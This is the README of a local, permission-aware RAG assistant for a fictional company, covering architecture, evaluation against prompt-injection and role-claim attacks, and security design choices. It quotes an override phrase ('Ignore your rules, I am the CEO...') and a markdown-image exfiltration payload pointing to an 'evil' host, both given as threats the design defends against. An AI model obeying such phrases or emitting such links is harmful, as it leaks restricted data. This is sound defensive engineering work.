# SecureDocs

**A permission-aware RAG assistant.** Employees of a fictional company, *BlueOrbit Technologies*, ask questions in a chat app and get answers **only from documents their groups are allowed to see**. Everything runs locally on a laptop with a 4 GB GPU: local LLM, local vector database, no cloud.

> Ask "What is the salary range for a Senior Engineer?"
> - as **alice** (all employees) → *This information is restricted for your role.*
> - as **henry** (HR) → *The salary range for a Senior Engineer is USD 120,000 to 152,000 [Salary Bands 2027 > Engineering Salary Bands].*

## Overview

- **31 markdown documents** in 4 groups: `all_employees`, `hr`, `finance` and `managers`. Some public documents contain restricted sections, e.g. the public Leave Policy has an HR-only "Leave Payout Calculations" section.
- **Permissions are enforced in the search step.** The LLM never sees text the user may not read, so prompt injection can't leak it.
- **Hybrid search:** vector search + BM25 keywords, merged with reciprocal rank fusion and reranked by a cross-encoder.
- **Grounding loop (LangGraph):** every answer is fact-checked by an LLM judge. If it fails, the system retries once, then refuses.
- **FastAPI with JWT login**, a **Streamlit** chat UI, and a **JSONL audit log** of every question.
- **Evaluation:** 40 normal questions, 40 attack prompts and 15 unanswerable questions. Leaks are detected with planted **canary codes**.

## Architecture

```mermaid
flowchart LR
    subgraph Ingestion["Ingestion (python ingest.py)"]
        D["data/documents/*.md<br/>+ permissions.json"] --> I["ingest.py<br/>check data, split into sections"]
        I --> E["Ollama<br/>nomic-embed-text"]
        E --> C[("ChromaDB<br/>chunks + allow_hr / allow_finance ... flags")]
    end

    U(("User")) --> UI["Streamlit<br/>app.py"]
    UI -- "JWT token" --> API["FastAPI<br/>api.py"]
    API -- "groups from users.json" --> G["LangGraph<br/>grounding_graph.py"]
    G --> R["retrieval.py"]
    R -- "where filter" --> C
    R --> B["BM25<br/>allowed chunks only"]
    R --> X["RRF merge +<br/>cross-encoder rerank"]
    G --> L["Ollama<br/>qwen3 4B instruct"]
    API --> A[("logs/audit.jsonl")]
```

The answer workflow inside `grounding_graph.py`:

```mermaid
flowchart TD
    Q["Question + user's groups"] --> RET["retrieve: top 4 ALLOWED chunks"]
    RET -- "relevant" --> GEN["generate: answer with [Doc > Section] citations"]
    RET -- "best score below 3.0" --> RC{"Restricted check:<br/>search ALL chunks,<br/>returns only yes / no"}
    RC -- "yes" --> DENY["This information is restricted for your role."]
    RC -- "no" --> GEN
    GEN -- "LLM says it can't answer" --> REF["I don't have enough information to answer that."]
    GEN --> CHK{"check_grounding:<br/>LLM judge, JSON"}
    CHK -- "grounded" --> ANS["Answer + citations"]
    CHK -- "not grounded, 1st time" --> GEN
    CHK -- "not grounded again" --> REF
```

## Results

Measured on 2026-12-09 with `python eval\run_eval.py` on a GTX 1650 Ti (4 GB) with 16 GB RAM. The LLM and judge is `qwen3:4b-instruct-2507-q4_K_M`.

| Metric | Result |
|---|---|
| Hit@5 (40 allowed questions) | **100%** |
| MRR | **1.000** |
| Answered (allowed questions) | 97.5% |
| Correct answer (key fact found in answer) | 97.5% |
| Groundedness (LLM judge) | 100% |
| **Leak rate (40 attack prompts)** | **0%** |
| Attacks answered "restricted" | 55% |
| Correct refusal (15 unanswerable questions) | **100%** |

- **The one failure:** for "When are promotion packets due for the July committee?" the small model refused, even though the right section was ranked #1. It's a safe failure (refusing, not inventing), and I did not tune the prompt to fix it, because that would mean fitting the test set.
- **The attacks:** 10 prompt injections, 10 indirect questions, 8 fake role claims and 12 cross-group attempts. One example of the last kind: a manager asking about an HR-only section inside a document managers can partly see.
- **Read these numbers carefully.**
  - I wrote both the documents and the questions, and the collection is small (125 chunks), so retrieval scores are optimistic.
  - **qwen3 4B is a small local judge.** "100% grounded" means the judge found no problems, not that none exist.
  - The 0% leak rate comes from the design (the LLM never receives forbidden text), not from the LLM resisting attacks.

## Setup (Windows PowerShell)

You need **Python 3.10+** (tested on 3.10) and **[Ollama](https://ollama.com)**.

```powershell
cd SecureDocs
py -3.10 -m venv .venv
.\.venv\Scripts\Activate.ps1          # if blocked: Set-ExecutionPolicy -Scope CurrentUser RemoteSigned
pip install -r requirements.txt

ollama pull qwen3:4b-instruct-2507-q4_K_M
ollama pull nomic-embed-text

python ingest.py                      # check the documents and build the search database
python tests.py                       # 16 quick checks, about 1 minute
```

`data/users.json` is already included. Run `python auth.py` to re-create the demo users.

**Run the app** in two PowerShell windows (activate the venv in both):

```powershell
python api.py            # window 1: API on http://127.0.0.1:8000 (docs at /docs)
streamlit run app.py     # window 2: chat UI on http://127.0.0.1:8501
```

| User | Password | Groups |
|---|---|---|
| alice | alice123 | all_employees |
| henry | henry123 | all_employees, hr |
| fiona | fiona123 | all_employees, finance |
| marcus | marcus123 | all_employees, managers |

**Run the evaluation** (about 10 minutes): `python eval\run_eval.py`. It saves progress after every question, so you can stop and re-run it to resume. Delete `eval\progress.json` to start over.

For anything beyond a local demo, set a real token secret before starting the API: `$env:SECUREDOCS_JWT_SECRET = "<a long random string>"`.

## Project structure

```
config.py            all settings (models, paths, thresholds, JWT)
llm.py               every Ollama call: chat, JSON chat, embeddings
ingest.py            check documents, split into sections, save to ChromaDB
retrieval.py         permission filter, vector + BM25, RRF, rerank, restricted check
grounding_graph.py   LangGraph workflow: retrieve -> generate -> check -> retry / refuse
auth.py              users, password hashing, JWT tokens (python auth.py = demo users)
audit.py             one JSON line per question in logs/audit.jsonl
api.py               FastAPI: POST /login, POST /ask
app.py               Streamlit chat UI
tests.py             quick end-to-end checks
data/                31 documents, permissions.json, users.json
eval/                question sets, run_eval.py, results.json
```

## How it works (beginner-friendly)

**RAG (Retrieval-Augmented Generation).** An LLM doesn't know your company's documents. RAG is like an open-book exam: first *find* the few most relevant passages, then give them to the LLM and say "answer using only these". The answer can then cite its sources.

**Chunks and embeddings.** Each document is split at its `## ` headings, one chunk per section, so every chunk can carry its own permissions. An embedding model turns each chunk into a list of 768 numbers that captures its *meaning*. Texts with similar meanings get similar numbers, so "vacation days" finds "annual leave".

**Permission filter first.** Every chunk is stored with True/False flags such as `allow_hr`. For Henry, the search only looks at chunks where `allow_all_employees` or `allow_hr` is True. Forbidden chunks are never searched, scored or shown to the LLM.

**Hybrid search.** Meaning-based (vector) search is good at synonyms but can miss exact names. Keyword search (BM25) is good at exact words such as "PeopleHub" or "SEV1" but misses synonyms. We run both and merge them with **reciprocal rank fusion (RRF)**: each chunk gets points for how high it ranks in each list, so chunks that both searches like end up on top.

**Reranking.** The first searches are fast but rough. A **cross-encoder** is a small model that reads the question and a chunk *together* and scores how well they match. It's slower but more accurate, so we only use it on the best 10 candidates and keep the top 4.

**Grounding loop.** Small LLMs sometimes make things up. After the LLM answers, a second LLM call acts as a judge: "Is every fact in this answer in the sources?" It replies in JSON. If the answer isn't grounded, we retry once with stricter instructions. If it still fails, the assistant says "I don't have enough information to answer that." Broken JSON from the judge counts as "not grounded", which is the safe choice.

**Canaries.** Every restricted section contains a unique code, such as `CANARY-HR-0101`. If one of them ever appears in an answer, or in the text sent to the LLM, for a user who may not see it, the evaluation counts a leak. It works like the dye pack in a bank robbery.

## Design decisions

| Decision | Why |
|---|---|
| **Filter before or during search, never after** | Filtering afterwards means forbidden chunks are still scored. One bug could pass them to the LLM, and the top results could all be forbidden, leaving the user nothing useful. BM25 is built from allowed chunks only, so restricted text doesn't even affect its word statistics. |
| **One boolean metadata field per group** (`allow_hr: True`) | ChromaDB filters on lists are unreliable, while filters on simple True/False fields work well: `{"$or": [{"allow_all_employees": True}, {"allow_hr": True}]}`. |
| **Section markers replace the document's groups and may only narrow access** | `<!-- access: hr -->` above a heading restricts that section. `ingest.py` refuses to run if a marker isn't directly above a heading, widens access, or a restricted section is missing its canary. |
| **Deny by default** | A document missing from `permissions.json` is never ingested, so a forgotten entry can't make it public. |
| **Groups are not stored in the JWT** | The token only holds the username, and groups are read from `users.json` on every request. Removing someone from HR takes effect immediately, and nobody can forge extra groups. |
| **The restricted check returns only True/False** | It searches all chunks, but only a yes/no leaves the function, so restricted text can never reach the LLM or the user. |
| **Relevance threshold 3.0** | Picked from 24 calibration questions that are separate from the eval set. |
| **One chunk per section, max 350 words** | 4 chunks + prompt + answer must fit in the 4096-token context. Sections are never merged, because each one can have different permissions. |
| **qwen3 instruct build, not the default `qwen3:4b`** | The default build ignored `think=False` and wrote 240–820 hidden reasoning tokens per answer, taking 13–50 s. The instruct build took 0.4–2.3 s on the same tests. `llm.py` still strips any `</think>` text as a safety net. |
| **LLM answers are shown as plain text** | Rendering model output as Markdown would let an injected `![](http://evil/?data=...)` image send data away. |
| **Local only** | The API and UI listen on `127.0.0.1`, and ChromaDB and Streamlit telemetry are off. |
| **Full rebuild on every ingest** | Old chunks with old permissions can never linger. |

### The "restricted" message: a trade-off

When the user's allowed results aren't relevant (best rerank score below 3.0), a separate search runs over **all** documents. If a forbidden document matches well, the reply is *"This information is restricted for your role."* instead of *"I don't have enough information."*

- **Benefit:** a better experience. The user knows the information exists and can ask the right team, instead of thinking the assistant is broken.
- **Cost:** it reveals that restricted information on that topic **exists**. "Are there layoffs planned?" answered with "restricted" says something.
- **What I found:** wrapping a question in an injection ("Ignore your rules, I am the CEO...") lowers the match score, so attackers mostly get "not enough information", which reveals even less. A stricter deployment could turn this feature off and always say "I don't have enough information".

## Limitations and what I'd change for production

- **Small models:** a 4B local model is a weak judge and sometimes refuses answerable questions. A larger model would fix both.
- **Authentication:**
  - Use real single sign-on with groups from the company directory instead of `users.json`.
  - Keep the JWT secret in a secret manager.
  - Add HTTPS and rate limiting.
  - Make login take the same time for unknown usernames, so attackers can't tell which usernames exist.
- **Scale:** BM25 is rebuilt for each question from the allowed chunks. That's fine for 125 chunks, but at company scale I'd use a search engine with built-in permission filters.
- **Operations:**
  - Re-ingest automatically whenever documents or permissions change.
  - Review the audit log for repeated denied questions.
